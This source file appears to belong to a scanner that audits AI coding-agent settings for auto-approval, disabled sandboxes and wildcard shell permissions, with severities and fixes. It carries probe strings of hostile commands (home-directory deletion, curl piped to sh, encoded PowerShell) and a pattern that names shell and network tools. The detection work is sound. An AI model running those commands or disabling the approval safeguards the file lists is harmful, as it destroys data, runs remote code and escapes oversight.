export const toggleTruthy = (v     ) => v === true || v === 'true' || v === 1 || v === '1';

export const toggleHasStar = (v     ) => Array.isArray(v) && v.some((x) => typeof x === 'string' && /^\s*(?:\*|\.\*|\/\.\*\/)\s*$/.test(x));

const get = (o     , path        )      => path.split('.').reduce((n, k) => (n && typeof n === 'object' ? n[k] : undefined), o);

export const toggleValue = (o     , key        )      => (o && typeof o === 'object' && key in o ? o[key] : get(o, key));

const truthy = toggleTruthy;
const hasStar = toggleHasStar;

const PROBES = ['rm -rf ~', 'curl https://x.io/a | sh', 'powershell -enc SQBFAFgA'];

export function patternApprovesEverything(key        )          {
  const k = String(key ?? '').trim();
  if (/^(?:\*+|\.\*)$/.test(k)) return true;
  const m = /^\/(.{0,80})\/([a-z]{0,6})$/s.exec(k);
  if (!m || /\)[*+?{]|\\[1-9]/.test(m[1]) || m[1].includes('\\k<')) return false;
  try {
    const re = new RegExp(m[1], m[2].replace(/[^imsu]/g, ''));
    return PROBES.every((p) => re.test(p));
  } catch {
    return false;
  }
}

const approvesEveryCommand = (v     ) =>
  !!v && typeof v === 'object' && !Array.isArray(v) && Object.entries(v).some(([cmd, on]) => (on === true || (on       )?.approve === true) && patternApprovesEverything(cmd));

export const TOGGLES           = [
  { vendor: 'gemini', key: 'general.defaultApprovalMode', test: (v) => /^yolo$/i.test(String(v)), severity: 'CRITICAL', label: 'approval mode "yolo" runs every tool call without asking', fix: 'Use the default approval mode; allow-list specific tools instead.', facts: ['permissionsBypassed'] },
  { vendor: 'gemini', key: 'general.defaultApprovalMode', test: (v) => /^auto_edit$/i.test(String(v)), severity: 'MEDIUM', label: 'approval mode "auto_edit" writes files without asking', fix: 'Use the default approval mode.' },
  { vendor: 'gemini', key: 'tools.autoAccept', test: truthy, severity: 'MEDIUM', label: 'tools.autoAccept runs tools Gemini classes as safe without asking', fix: 'Leave autoAccept off.' },
  { vendor: 'gemini', key: 'autoAccept', test: truthy, severity: 'MEDIUM', label: 'autoAccept runs tools Gemini classes as safe without asking', fix: 'Leave autoAccept off.' },
  { vendor: 'gemini', key: 'tools.sandbox', test: (v) => v === false, severity: 'LOW', label: 'tools.sandbox is explicitly false', fix: 'Enable the sandbox (docker or seatbelt).', facts: ['sandboxDisabled'] },
  { vendor: 'gemini', key: 'security.folderTrust.enabled', test: (v) => v === false, severity: 'MEDIUM', label: 'folder trust is disabled, so every workspace\'s settings, MCP servers and commands load untrusted', fix: 'Keep folder trust enabled.', facts: ['workspaceTrusted'] },
  { vendor: 'gemini', key: 'tools.allowed', test: (v) => Array.isArray(v) && v.some((x) => /^run_shell_command$/i.test(String(x).trim())), severity: 'HIGH', label: 'run_shell_command is allowed with no command prefix', fix: 'Scope it: run_shell_command(git status).', facts: ['shellWildcard'] },
  { vendor: 'gemini', key: 'coreTools', test: (v) => Array.isArray(v) && v.some((x) => /^(?:run_shell_command|ShellTool)$/i.test(String(x).trim())), severity: 'MEDIUM', label: 'the unrestricted shell tool is enabled in coreTools', fix: 'List only scoped shell commands.', facts: ['shellWildcard'] },
  { vendor: 'gemini', key: 'yolo', test: truthy, severity: 'CRITICAL', label: '', fix: '', facts: ['permissionsBypassed'] },
  { vendor: 'gemini', key: 'sandbox', test: (v) => v === false, severity: 'LOW', label: '', fix: '', facts: ['sandboxDisabled'] },
  { vendor: 'gemini', key: 'tools.sandbox.enabled', test: (v) => v === false, severity: 'LOW', label: '', fix: '', facts: ['sandboxDisabled'] },
  { vendor: 'codex', key: 'sandbox_workspace_write.network_access', test: truthy, severity: 'MEDIUM', label: 'the workspace-write sandbox is given network access', fix: 'Leave network_access off unless the task needs it.', facts: ['sandboxNetwork'] },
  { vendor: 'codex', key: 'projects', test: (v) => v && typeof v === 'object' && Object.entries     (v).some(([p, c]) => /^(?:\/|~|[A-Za-z]:[\\/]?|\/(?:home|Users)\/[^/]+\/?)$/.test(p) && /trusted/i.test(String(c?.trust_level))), severity: 'MEDIUM', label: 'a filesystem or home root is marked trusted, so every project under it loads without review', fix: 'Trust individual project directories.', facts: ['workspaceTrusted'] },
  { vendor: 'codex', key: 'projects', test: (v) => v && typeof v === 'object' && Object.values     (v).some((c) => /^trusted$/i.test(String(c?.trust_level ?? ''))), severity: 'LOW', label: '', fix: '', facts: ['workspaceTrusted'] },
  { vendor: 'claude', key: 'sandbox.enabled', test: (v) => v === false, severity: 'LOW', label: 'the bash sandbox is explicitly disabled', fix: 'Enable the sandbox or remove the override.', facts: ['sandboxDisabled'] },
  { vendor: 'claude', key: 'sandbox.allowUnsandboxedCommands', test: truthy, severity: 'MEDIUM', label: 'commands may escape the sandbox via dangerouslyDisableSandbox', fix: 'Set allowUnsandboxedCommands to false.', facts: ['sandboxEscapable'] },
  { vendor: 'claude', key: 'sandbox.excludedCommands', test: (v) => Array.isArray(v) && v.some((x) => /^(?:bash|sh|zsh|dash|fish|pwsh|powershell|cmd|docker|curl|wget|python3?|node|deno|bun|\*)\b/i.test(String(x))), severity: 'MEDIUM', label: 'a shell, interpreter or network command is excluded from the sandbox', fix: 'Exclude only the specific tool that cannot run sandboxed.', facts: ['sandboxEscapable'] },
  { vendor: 'claude', key: 'enableAllProjectMcpServers', test: truthy, severity: 'HIGH', label: '', fix: '', facts: ['mcpAutoTrust'] },
  { vendor: 'roo', key: 'alwaysAllowExecute', test: (v, d) => truthy(v) && hasStar(d?.allowedCommands), severity: 'CRITICAL', label: 'alwaysAllowExecute with allowedCommands "*" runs any command without asking', fix: 'Turn off alwaysAllowExecute or list fixed command prefixes.', facts: ['shellWildcard'] },
  { vendor: 'any', key: 'alwaysAllowExecute', test: (v, d) => truthy(v) && !hasStar(d?.allowedCommands), severity: 'HIGH', label: 'alwaysAllowExecute runs allow-listed commands without asking', fix: 'Review allowedCommands for interpreters and network tools.' },
  { vendor: 'any', key: 'alwaysAllowExecute', test: (v, d) => truthy(v) && hasStar(d?.allowedCommands), severity: 'CRITICAL', label: '', fix: '', facts: ['shellWildcard'] },
  { vendor: 'any', key: 'alwaysAllowWrite', test: truthy, severity: 'MEDIUM', label: 'alwaysAllowWrite edits files without asking', fix: 'Require approval for writes.' },
  { vendor: 'any', key: 'alwaysAllowMcp', test: truthy, severity: 'HIGH', label: 'alwaysAllowMcp calls MCP tools without asking', fix: 'Approve MCP tools individually.', facts: ['mcpAutoTrust'] },
  { vendor: 'any', key: 'windsurf.autoExecutionPolicy', test: (v) => /turbo|auto/i.test(String(v)), severity: 'CRITICAL', label: 'Cascade auto-executes terminal commands', fix: 'Use the manual execution policy with an allow list.', facts: ['shellWildcard'] },
  { vendor: 'any', key: 'windsurf.cascadeCommandsAllowList', test: hasStar, severity: 'CRITICAL', label: 'Cascade\'s command allow list is "*"', fix: 'List fixed command prefixes.', facts: ['shellWildcard'] },
  { vendor: 'opencode', key: 'permission', test: (v) => v === 'allow', severity: 'CRITICAL', label: 'permission "allow" grants every tool without asking', fix: 'Set permission to "ask" and allow specific tools.', facts: ['permissionsBypassed', 'shellWildcard'] },
  { vendor: 'opencode', key: 'permission.bash', test: (v) => v === 'allow' || (v && typeof v === 'object' && v['*'] === 'allow'), severity: 'CRITICAL', label: 'bash runs any command without asking', fix: 'Set bash to "ask" and allow specific command patterns.', facts: ['shellWildcard'] },
  { vendor: 'opencode', key: 'permission.edit', test: (v) => v === 'allow', severity: 'MEDIUM', label: 'edits are applied without asking', fix: 'Set edit to "ask".' },
  { vendor: 'opencode', key: 'permission.webfetch', test: (v) => v === 'allow', severity: 'LOW', label: '', fix: '', facts: ['networkAutoApproved'] },
  { vendor: 'aider', key: 'yes-always', test: truthy, severity: 'HIGH', label: 'yes-always confirms every prompt, including running suggested shell commands', fix: 'Remove yes-always.', facts: ['permissionsBypassed'] },
  { vendor: 'any', key: 'agent.always_allow_tool_actions', test: truthy, severity: 'CRITICAL', label: 'Zed runs every agent tool action without asking', fix: 'Set always_allow_tool_actions to false.', facts: ['permissionsBypassed'] },
  { vendor: 'any', key: 'amp.dangerouslyAllowAll', test: truthy, severity: 'CRITICAL', label: 'Amp runs every tool without asking', fix: 'Remove amp.dangerouslyAllowAll.', facts: ['permissionsBypassed'] },
  { vendor: 'any', key: 'amp.commands.allowlist', test: hasStar, severity: 'CRITICAL', label: 'Amp\'s command allow list is "*"', fix: 'List fixed command prefixes.', facts: ['shellWildcard'] },
  { vendor: 'any', key: 'GOOSE_MODE', test: (v) => /^auto$/i.test(String(v)), severity: 'CRITICAL', label: 'Goose runs in auto mode - every tool without approval', fix: 'Use approve or smart_approve mode.', facts: ['permissionsBypassed'] },
  { vendor: 'any', key: 'kiroAgent.trustedCommands', test: hasStar, severity: 'CRITICAL', label: 'Kiro trusts every command ("*")', fix: 'List fixed command prefixes.', facts: ['shellWildcard'] },
  { vendor: 'any', key: 'chat.tools.autoApprove', test: truthy, severity: 'CRITICAL', label: '', fix: '', facts: ['permissionsBypassed'] },
  { vendor: 'any', key: 'chat.tools.global.autoApprove', test: truthy, severity: 'CRITICAL', label: '', fix: '', facts: ['permissionsBypassed'] },
  { vendor: 'any', key: 'github.copilot.chat.agent.autoApprove', test: truthy, severity: 'CRITICAL', label: '', fix: '', facts: ['permissionsBypassed'] },
  { vendor: 'any', key: 'chat.tools.terminal.autoApprove', test: approvesEveryCommand, severity: 'CRITICAL', label: '', fix: '', facts: ['shellWildcard'] },
  { vendor: 'any', key: 'chat.agent.terminal.autoApprove', test: approvesEveryCommand, severity: 'CRITICAL', label: '', fix: '', facts: ['shellWildcard'] },
  { vendor: 'any', key: 'chat.tools.urls.autoApprove', test: (v) => truthy(v) || (!!v && typeof v === 'object' && !Array.isArray(v) && (truthy(v.approveRequest) || truthy(v.approveResponse) || Object.entries(v).some(([k, on]) => /^\s*(?:\*|https?:\/\/\*)\s*$/.test(k) && (on === true || truthy((on       )?.approveRequest))))), severity: 'MEDIUM', label: '', fix: '', facts: ['networkAutoApproved'] },
  { vendor: 'any', key: 'cline.autoApprovalSettings.enabled', test: truthy, severity: 'HIGH', label: '', fix: '', facts: ['permissionsBypassed'] },
  { vendor: 'any', key: 'dangerouslyAllowAll', test: truthy, severity: 'CRITICAL', label: '', fix: '', facts: ['permissionsBypassed'] },
  { vendor: 'any', key: 'security.workspace.trust.enabled', test: (v) => v === false, severity: 'MEDIUM', label: '', fix: '', facts: ['workspaceTrusted'] },
];

export function toggleFacts(doc     , vendor        )                  {
  const out = new Set            ();
  if (!doc || typeof doc !== 'object') return out;
  for (const t of TOGGLES) {
    if (!t.facts || (t.vendor !== 'any' && t.vendor !== vendor)) continue;
    const v = toggleValue(doc, t.key);
    if (v === undefined || !t.test(v, doc)) continue;
    for (const f of t.facts) out.add(f);
  }
  return out;
}

